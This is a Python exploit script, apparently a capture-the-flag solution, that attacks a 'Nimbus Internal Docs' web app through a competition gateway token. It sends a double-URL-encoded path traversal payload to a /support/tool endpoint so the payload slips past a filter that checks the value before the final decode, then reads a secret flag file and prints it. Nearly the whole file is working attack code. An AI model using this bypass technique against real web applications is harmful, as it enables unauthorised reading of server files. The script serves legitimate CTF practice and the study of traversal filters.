import argparse
import html
import re
from urllib.parse import unquote
from urllib.parse import parse_qsl, urlparse

import requests


DEFAULT_GATEWAY = (
    "gateway.sanchoi.iahn.hanoi.vn:30038"
    "?fctftoken=eyJleHAiOjE3NzU4Nzg5NTMsInJvdXRlIjoidGVhbS0xMC0yMC1uaW1idXMtaW50ZXJuYWwt"
    "ZG9jcy0xNzc1ODc3MTQ0In0.grMR6bo4ehp555WIAbg_9amH0rUfSm9_S-W7-Cb1khg"
)
PAYLOAD = "%252e%252e%252fsecret%252fflag.txt"


def log_step(number, title):
    print(f"[STEP {number}] {title}")


def log_info(message):
    print(f"  - {message}")


def parse_gateway(gateway):
    parsed = urlparse("http://" + gateway)
    base_url = f"{parsed.scheme}://{parsed.netloc}"
    query = dict(parse_qsl(parsed.query, keep_blank_values=True))
    if "fctftoken" not in query:
        raise SystemExit("Gateway is missing fctftoken")
    return base_url, query["fctftoken"]


def bootstrap_session(session, base_url, token):
    response = session.get(
        f"{base_url}/?fctftoken={token}",
        allow_redirects=False,
        timeout=10,
    )
    if response.status_code != 302:
        raise SystemExit(
            f"Gateway bootstrap failed: HTTP {response.status_code}\n{response.text}"
        )


def extract_preview_text(page):
    status_match = re.search(r"Result status:\s*([0-9]+)", page)
    content_match = re.search(r'<pre class="content">(.*?)</pre>', page, re.S)
    if not status_match or not content_match:
        raise SystemExit("Could not parse support preview response")
    status_code = int(status_match.group(1))
    content = html.unescape(content_match.group(1))
    return status_code, content


def main():
    parser = argparse.ArgumentParser(
        description="Exploit Nimbus Internal Docs via double-decoded path traversal."
    )
    parser.add_argument(
        "--gateway",
        default=DEFAULT_GATEWAY,
        help="Gateway URL in the form host:port?fctftoken=...",
    )
    parser.add_argument(
        "--payload",
        default=PAYLOAD,
        help="Asset payload sent to /support/tool",
    )
    args = parser.parse_args()

    log_step(1, "Parse gateway and extract token")
    base_url, token = parse_gateway(args.gateway)
    log_info(f"Base URL: {base_url}")
    log_info(f"Token length: {len(token)}")
    log_info(f"Raw payload: {args.payload}")

    session = requests.Session()
    session.trust_env = False

    log_step(2, "Explain the bypass idea")
    first_decode = unquote(args.payload)
    second_decode = unquote(first_decode)
    log_info(f"After first decode:  {first_decode}")
    log_info(f"After second decode: {second_decode}")
    log_info("The filter checks the raw value before the final unquote() in app.py")

    log_step(3, "Bootstrap session through the gateway")
    bootstrap_session(session, base_url, token)
    log_info(f"Cookies after bootstrap: {session.cookies.get_dict()}")

    log_step(4, "Send traversal payload to support preview")
    response = session.get(f"{base_url}/support/tool?asset={args.payload}", timeout=10)
    if not response.ok:
        raise SystemExit(f"Exploit request failed: HTTP {response.status_code}\n{response.text}")
    log_info(f"HTTP status: {response.status_code}")
    log_info(f"Final URL: {response.url}")

    log_step(5, "Extract preview body and recover the flag")
    status_code, content = extract_preview_text(response.text)
    log_info(f"Preview status: {status_code}")
    print()
    print("[RESULT] Preview content")
    print(content.strip())


if __name__ == "__main__":
    main()
